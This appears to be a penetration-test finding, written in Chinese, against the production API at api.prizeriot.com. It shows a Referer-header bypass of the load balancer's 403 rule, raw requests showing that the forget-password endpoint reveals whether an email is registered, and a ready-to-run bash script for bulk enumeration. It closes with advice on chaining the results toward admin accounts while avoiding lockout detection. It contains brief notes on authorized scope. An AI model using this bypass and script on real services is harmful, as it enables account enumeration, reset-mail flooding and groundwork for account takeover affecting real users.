# api.prizeriot.com 忘记密码接口未鉴权 + 邮箱存在性枚举

## 一、前置条件

1. **绕过 AWS ALB**：api.prizeriot.com 前置 ALB 有固定 403 listener 规则（`server: awselb/2.0`，响应体约 520B）。放行条件实测为请求头 `Referer` 含 `"prizeriot.com"` 子串，用 `https://prizeriot.com/` 即可。
   - 同一绕过点见既有条目 `prizeriot-prod-api-alb-referer-substring-bypass`（可先拿来确认基线 403 vs 200）。
2. **无需任何凭证**：无 Cookie、无 Authorization、无 CSRF token、无验证码。
3. 入口：`POST https://api.prizeriot.com/api/v1/user/forget-password`，`Content-Type: application/json`，body `{"email":"..."}`。

## 二、实测三段请求/响应（原样）

### 1) 空 body —— 证明 body 校验在鉴权之前

```
POST /api/v1/user/forget-password HTTP/2
Host: api.prizeriot.com
Referer: https://prizeriot.com/
Content-Type: application/json

{}
```

```
HTTP/2 400
{"data":{},"errors":{"statusCode":400,"error":"RequestValidationError","code":1002,"explanation":{"body":["data must have required property 'email'"]}}}
```

### 2) 不存在的邮箱 —— 专属 404/3122

```
{"email":"nobody_zzz_9911@example.com"}
```

```
HTTP/2 404
{"data":{},"errors":{"statusCode":404,"error":"EMAIL_NOT_EXISTS","message":"Email Not Exists","code":3122,"explanation":"The provided email address does not exist in our records..."}}
```

### 3) 已注册邮箱 —— 200 且真实发信

```
{"email":"<自建 mail.tm 邮箱>"}
```

```
HTTP/2 200
{"data":{"message":"Mail has been send to yours registered email address to reset password."},"errors":[]}
```

邮件侧用 api.mail.tm 临时邮箱账号确认收到重置密码来信 —— 说明该 200 不只是"看起来成功"，而是真的派发了 reset password token 邮件。

## 三、判据（枚举 oracle）

| 现象 | 结论 |
|---|---|
| HTTP 404 + `errors.code == 3122` + `error == "EMAIL_NOT_EXISTS"` | 邮箱**未注册** |
| HTTP 200 + `data.message` 含 "Mail has been send" | 邮箱**已注册**，且已发重置令牌邮件 |
| HTTP 400 + `errors.code == 1002` | body 缺 `email` 字段（不是鉴权/风控） |
| HTTP 403 + `server: awselb/2.0` | 被 ALB 拦，检查 Referer 子串 |

无速率限制：连续请求未见 429 / 锁定 / 延时递增（仍建议 ≥1 req/s，避免给真实用户邮箱造成重置邮件轰炸）。

## 四、可复用脚本（bash）

```bash
#!/usr/bin/env bash
# 用法: ./enum.sh emails.txt [delay]
BASE='https://api.prizeriot.com/api/v1/user/forget-password'
DELAY="${2:-1}"
while read -r EM; do
  [ -z "$EM" ] && continue
  CODE=$(curl -sk --noproxy '*' -o /tmp/fp.json -w '%{http_code}' \
    -X POST "$BASE" \
    -H 'Referer: https://prizeriot.com/' \
    -H 'Content-Type: application/json' \
    --data-binary "{\"email\":\"$EM\"}")
  if [ "$CODE" = "200" ] && grep -q 'Mail has been send' /tmp/fp.json; then
    echo "EXISTS   $EM"
  elif [ "$CODE" = "404" ] && grep -q 'EMAIL_NOT_EXISTS' /tmp/fp.json; then
    echo "NOTEXIST $EM"
  else
    echo "UNKNOWN[$CODE] $EM  $(head -c 200 /tmp/fp.json)"
  fi
  sleep "$DELAY"
done < "$1"
```

## 五、为什么这条有后续价值

- 它是对**任意已注册邮箱**匿名派发 reset password token 邮件的唯一通道；后台 `/admin/reset-password` 流程消费的正是这一类 reset token。枚举出管理员/运营邮箱后，可与其他链路（后台 API 面、2FA 接口、reset token 校验缺陷）串联。
- 与「登录接口账号枚举」互补：忘记密码接口不涉及口令猜测，不会触发登录侧的风控/锁号计数，更"安静"。

## 六、边界与注意

- 只做了存在性判定与发信验证，**未**获得任何账号口令或会话，勿夸大为账号接管。
- 对真实用户邮箱高频打点会造成垃圾邮件副作用，仅在授权范围内低频使用。
- 若目标换成同族产品的其他环境，先做 ①② 两态基线，别直接假设 3122 错误码一致。
